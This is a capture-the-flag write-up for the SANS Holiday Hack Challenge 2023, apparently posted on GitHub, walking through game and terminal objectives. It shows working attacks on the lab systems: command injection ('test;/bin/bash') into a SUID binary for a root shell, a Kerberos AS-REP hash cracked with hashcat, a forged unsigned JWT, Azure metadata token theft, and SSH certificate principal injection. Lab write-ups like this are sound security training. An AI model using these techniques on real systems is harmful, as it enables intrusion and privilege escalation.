# Holiday Hack 2023, 6 Geese A-Lei-ing.

## Orientation
Talk to Jingle Ringford for your introduction, after accessing the terminal for a quick lesson on how to use them and do not forget the fishing pole before you leave.
To complete the terminal type `answer`.
 
![image](https://github.com/legacyboy/HH2023/assets/41591561/588b8ad3-c90e-44a8-88d9-617fc0e9d577)

 
![image](https://github.com/legacyboy/HH2023/assets/41591561/851c685e-e5d7-4039-b763-f1894c5cb7b2)

 
![image](https://github.com/legacyboy/HH2023/assets/41591561/6feb7803-9cdf-483e-a731-8c95a7daae74)

Once you have completed these you can set sail and hit the water. Leaving port if you head East, you will find Frosty’s Beach.

## Snowball Hero
Your first visit on Frosty’s Beach is Santa for an introduction and he will direct you to a snowball fight with Morcel Nougat.

![image](https://github.com/legacyboy/HH2023/assets/41591561/2061dbee-fb5e-42cb-88f1-8199884dab9c)

For initial inspection you can open the game in a new tab (Firefox), this will help to examine it.
There are a few variables we can use to alter the game in our favor from the console.

`player.health` can be altered to increase the amount of damage we can take.

`snowballDmg` if set to 0 will stop the opponents from damaging you, this will also give you more time to mess around.

To play in single player mode we need to enable it. Get the frames current source, you can do this by opening the frame in a new tab.  Winning in this tab will not get the achievement, we need to do it in the iframe.

    https://hhc23-snowball.holidayhackchallenge.com/room/?username=XXXX&roomId=XXXX&roomType=private&gameType=co-op&id=XXXX&dna=XXXXX&singlePlayer=false

We need `singlePlayer=true`.
Inspect the site with the developer tools, in chrome we need to get the frames location.

`window.location.href`

Copy what is returned, then set a new window.location.href.  With = and make sure to use “” and set singlePlayer=true.

![image](https://github.com/legacyboy/HH2023/assets/41591561/b1ca8380-b999-4a00-84d7-0bd8024ea339)

Let elf the dwarf do all the work.

Done.

![image](https://github.com/legacyboy/HH2023/assets/41591561/8bda9d19-8a49-4f53-a4d0-c802758ed2a8)

## Linux 101
Type yes to begin.

    Yes

List home dir

    ls

Now find the troll in the troll.

    cat troll

Now remove the troll in your home directory.

    rm troll

Print the present working directory using a command.

    pwd

Good job but it looks like another troll hid itself in your home directory. Find the hidden troll!

    ls -alh

Excellent, now find the troll in your command history.

    cat .bash_history

Find the troll in your environment variables.

    env

Next, head into the workshop

    cd workshop/

A troll is hiding in one of the workshop toolboxes. Use "grep" while ignoring case to find which toolbox the troll is in.

    cat *.txt | grep -i troll

A troll is blocking the present_engine from starting. Run the present_engine binary to retrieve this troll.

    chmod +x present_engine
    ./present_engine 

Trolls have blown the fuses in /home/elf/workshop/electrical. cd into electrical and rename blown_fuse0 to fuse0.

    cd electrical/
    mv blow_fuse0 fuse0

Now, make a symbolic link (symlink) named fuse1 that points to fuse0

    ln -s fuse0 fuse1

Make a copy of fuse1 named fuse2.

    cp fuse1 fuse2

We need to make sure trolls don't come back. Add the characters "TROLL_REPELLENT" into the file fuse2.

    echo "TROLL_REPELLENT" > fuse2

Find the troll somewhere in /opt/troll_den.

    cd /opt/troll_den
    find . -type f | grep -i troll
      ./apps/showcase/src/main/resources/tRoLl.6253159819943018
    cd /opt/apps/showcase/src/main/resources/
    ls

Find the file somewhere in /opt/troll_den that is owned by the user troll.

    find /opt/troll_den -type f -exec ls -alh {} \; | grep -i troll | grep -iv root

Find the file created by trolls that is greater than 108 kilobytes and less than 110 kilobytes located somewhere in /opt/troll_den.

    find /opt/troll_den -type f -exec ls -alh {} \; | grep 109

List running processes to find another troll.

    ps -aux

The 14516_troll process is listening on a TCP port. Use a command to have the only listening port display to the screen.

    netstat -an

The service listening on port 54321 is an HTTP server. Interact with this server to retrieve the last troll.

    curl localhost:54321;echo

Your final task is to stop the 14516_troll process to collect the remaining presents.

    netstat -nlp
      Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name 
      tcp        0      0 0.0.0.0:54321           0.0.0.0:*               LISTEN      13792/python3
    kill -9 13792

Congratulations, you caught all the trolls and retrieved all the presents!
Type "exit" to close...

    Exit

![image](https://github.com/legacyboy/HH2023/assets/41591561/210e974b-03ad-4d85-861d-de8f359a5452)


## Reportinator

There are 9 items in the report that can either be true or false.  
You could read the entire report and try to select the AI hallucinations, which I did, and I was not successful at.  
Or as a backup plan you could use the inspector and some curl and try all 512 combinations of 9 bits. Which is way faster.  
If you want to do even less work, you could ask chatgtp to do all of the thinking for you too.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/3cab94e8-8db9-4d67-b36a-457f7b0a6caa)

I did the process in perl.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/87dd836a-40ed-4103-b594-d39a8f044413)

The correct answer is.  
`input-1=0&input-2=0&input-3=1&input-4=0&input-5=0&input-6=1&input-7=0&input-8=0&input-9=1`

![image](https://github.com/legacyboy/HH2023/assets/41591561/0faed18d-10fa-4bf9-8e8b-78456876405f)

## Azure 101

This is an excellent exercise for chatgtp to do.  Just ask for directions and it will return what you need.  
You may not know this but the Azure cli help messages are very easy to access. First, try typing: az help | less  
 
    az help | less  
Next, you've already been configured with credentials. Use 'az' and your 'account' to 'show' your current details and make sure to pipe to less ( | less )

    az accout show
Excellent! Now get a list of resource groups in Azure.

    az group list
Ok, now use one of the resource groups to get a list of function apps.

    az functionapp list --resource-group northpole-rg1 --output table
Find a way to list the only VM in one of the resource groups you have access to.

    az vm list --resource-group northpole-rg2 --output table
Find a way to invoke a run-command against the only Virtual Machine (VM) so you can RunShellScript and get a directory listing to reveal a file on the Azure VM.

    az vm run-command invoke --resource-group northpole-rg2 --name NP-VM1 --command-id RunShellScript --scripts "ls -l /"

![image](https://github.com/legacyboy/HH2023/assets/41591561/9dd3d54f-a1ed-4a4c-9539-6be518321c6a)

## Linux PrivEsc
The target of this attack is going to be simplecopy.  
Since it runs as a specific user and not as the user running it we can do some command injection to get what we need.  

    find / -perm -u=s -type f 2>/dev/null 
    elf@4daececfe8fe:/$ ls -alh /usr/bin/simplecopy 
    -rwsr-xr-x 1 root root 17K Dec  2 22:17 /usr/bin/simplecopy
    touch 1
    /usr/bin/simplecopy 1 "test;/bin/bash"
    cat /etc/runtoanswer.YAML
    # The answer that the user is expected to enter - case sensitive
    # (This is optional - if you don't have an answer, then running this will immediately win)
    answer: "santa"
    root@d21054529526:/# cd root
    root@d21054529526:/root# ls
    runmetoanswer
    root@d21054529526:/root# ./runmetoanswer 
    Who delivers Christmas presents?

    > santa
    Your answer: santa

    Checking....
    Your answer is correct!

## Hashcat
    hashcat -a 0 -m 18200 -w 1 -u 1 --kernel-accel 1 --kernel-loops 1  hash.txt password_list.txt –force
    Approaching final keyspace - workload adjusted.  
    [$krb5asrep$23$alabaster_snowball@XMAS.LOCAL:22865a2bceeaa73227ea4021879eda02$8f07417379e610e2dcb0621462fec3675bb5a850aba31837d541e50c622dc5faee60e48e019256e466d29b4d8c43cbf5bf7264b12c21737499cfcb73d95a903005a6ab6d9689ddd2772b908fc0d0aef43bb34db66af1dddb55b64937d3c7d7e93a91a7f303fef96e17d7f5479bae25c0183e74822ac652e92a56d0251bb5d975c2f2b63f4458526824f2c3dc1f1fcbacb2f6e52022ba6e6b401660b43b5070409cac0cc6223a2bf1b4b415574d7132f2607e12075f7cd2f8674c33e40d8ed55628f1c3eb08dbb8845b0f3bae708784c805b9a3f4b78ddf6830ad0e9eafb07980d7f2e270d8dd1966:IluvC4ndyC4nes](mailto:$krb5asrep$23$alabaster_snowball@XMAS.LOCAL:22865a2bceeaa73227ea4021879eda02$8f07417379e610e2dcb0621462fec3675bb5a850aba31837d541e50c622dc5faee60e48e019256e466d29b4d8c43cbf5bf7264b12c21737499cfcb73d95a903005a6ab6d9689ddd2772b908fc0d0aef43bb34db66af1dddb55b64937d3c7d7e93a91a7f303fef96e17d7f5479bae25c0183e74822ac652e92a56d0251bb5d975c2f2b63f4458526824f2c3dc1f1fcbacb2f6e52022ba6e6b401660b43b5070409cac0cc6223a2bf1b4b415574d7132f2607e12075f7cd2f8674c33e40d8ed55628f1c3eb08dbb8845b0f3bae708784c805b9a3f4b78ddf6830ad0e9eafb07980d7f2e270d8dd1966:IluvC4ndyC4nes)!
    runtoanswer 
    What is the password for the hash in /home/elf/hash.txt ?

    > IluvC4ndyC4nes!
    Your answer: IluvC4ndyC4nes!

    Checking....
    Your answer is correct!


## ElfHunt

The hint talks about cookies, the cookie for the game is a JWT, the values in it are just base64 encoded.  
Start the game and inspect the cookie, copy the value out for elfhunt.org.  
Decode the value, we only need what is after the “.”.  
You will see that its value is {"speed":-500}, take a zero off {"speed":-50} then put it back to base64 and rebuild the cookie and then start the game again.  It will be much slower now.   

    eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzcGVlZCI6LTUwMH0

To:

    eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzcGVlZCI6LTUwLCJ3Ijp0cnVlfQ

Take note of the information provided in the journal entry.

![image](https://github.com/legacyboy/HH2023/assets/41591561/4987c71e-bbac-4b9f-be80-630d2fc03192)

## Certificate SSHenanigans

This is a little more challenging than the previous objectives. We know we must do the following.  

1. Use the monitor account to gain access to the server at ssh-server-vm.santaworkshopgeeseislands.org.
2. The server uses ssh certificates to control access and we have been giving a site to generate our own certificate.
3. Then somehow, we need to gain access to Alabaster’s TODO list.

Start with just gaining access to the ‘monitor’ account, generate a keypair.  Then take your public key and get it signed from the API site.  

    ssh-keygen -C 'monitor' -f monitor_ssh_key

Take monitor_ssh_key.pub, and copy it to the site. 
    https://northpole-ssh-certs-fa.azurewebsites.net/api/create-cert?code=candy-cane-twirl

We need it signed. Then the server will return our signed monitor key.

![image](https://github.com/legacyboy/HH2023/assets/41591561/49d03be3-5a8f-4550-8250-0dc3e229da8e)

Remember this coming in JSON we ONLY need the value of ssh_cert:, the rest you can leave out.  
Copy its contents to your .ssh/id_rsa.pub, you are also going to need to rename monitor_ssh_key to id_rsa can place it in the same directory. Then you can ssh in.  

    ssh [monitor@ssh-server-vm.santaworkshopgeeseislands.org](mailto:monitor@ssh-server-vm.santaworkshopgeeseislands.org)

Next escape from the application, a simple ctrl-c will do it. We are now on the server as monitor.  
Check /etc/ssh/auth_principals/, if you check monitor it has elf.  When we got our public key signed it listed the principal as elf so that is what is connecting the accounts.  If you look in alabaster it’s admin, so we need to get our principal to be ‘admin’. If we could see the source of application that does the signing, we might have an easier time. Keep this session open, we are going to need it to run the commands.  
Let’s get a token and we can start messing around.  We are aiming to accomplish item 4 from the pentest report.  

    curl 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F' -H Metadata:true -s

Again, the response is JSON, we just needed the value of access_token.  There is additional information in the token that we are going to need. We need resourcegroups and subscriptions. It is JWT so base64 its contents and find them.  

    "xms_mirid":"/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourcegroups/northpole-rg1/providers/Microsoft.ManagedIdentity/userAssignedIdentities/northpole-ssh-server-identity"

We want access to the source code for the app, one more step with that information.

    curl -X GET \
    'https://management.azure.com/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourceGroups/northpole-rg1/providers/Microsoft.Web/sites/northpole-ssh-certs-fa/sourcecontrols/web?api-version=2022-03-01' \
    -H ‘Authorization: Bearer TOKEN’

Ta-da!

`{"repoUrl":https://github.com/SantaWorkshopGeeseIslandsDevOps/northpole-ssh-certs-fa`

The parameter we need to alter is `principal`, I guess we could have guessed that. Lets make a new key for alabaster and have it signed with some santa magic.  
The parameter we need to alter is principal, I guess we could have guessed that. Lets make a new key for alabaster and have it signed with some santa magic.  

    ssh-keygen -C 'alabaster' -f alabaster_ssh_key

Just like before take alabaster_ssh_key.pub and get it signed. But we are going to use BURP to inject some additional information.  We want the parameter to be in the POST information and add in a new value for principal.  Make sure to include a “,” after your new entry.  

    {
      "principal": "admin",
      "ssh_pub_key":"KEY”
    }

We will get a response back now with our new signed alabaster (admin) key!  

    {
        "ssh_cert": "rsa-sha2-512-cert-v01@openssh.com 
    AAAAIXJzYS1zaGEyLTUxMi1jZXJ0LXYwMUBvcGVuc3NoLmNvbQAAACY2Nzc2NzI5NTg2N

Set it up just like the previous key, in .ssh with the pub version next to it named correctly. Be mindful of the permissions.  

    ssh [alabaster@ssh-server-vm.santaworkshopgeeseislands.org](mailto:alabaster@ssh-server-vm.santaworkshopgeeseislands.org)
    cat alabaster_todo.md
    # Geese Islands IT & Security Todo List

    - [X] Sleigh GPS Upgrade: Integrate the new "Island Hopper" module into Santa's sleigh GPS. Ensure Rudolph's red nose doesn't interfere with the signal.
    - [X] Reindeer Wi-Fi Antlers: Test out the new Wi-Fi boosting antler extensions on Dasher and Dancer. Perfect for those beach-side internet browsing sessions.
    - [ ] Palm Tree Server Cooling: Make use of the island's natural shade. Relocate servers under palm trees for optimal cooling. Remember to watch out for falling coconuts!
    - [ ] Eggnog Firewall: Upgrade the North Pole's firewall to the new EggnogOS version. Ensure it blocks any Grinch-related cyber threats effectively.
    - [ ] Gingerbread Cookie Cache: Implement a gingerbread cookie caching mechanism to speed up data retrieval times. Don't let Santa eat the cache!
    - [ ] Toy Workshop VPN: Establish a secure VPN tunnel back to the main toy workshop so the elves can securely access to the toy blueprints.
    - [ ] Festive 2FA: Roll out the new two-factor authentication system where the second factor is singing a Christmas carol. Jingle Bells is said to be the most secure.

Alabaster is making ‘Gingerbread’.
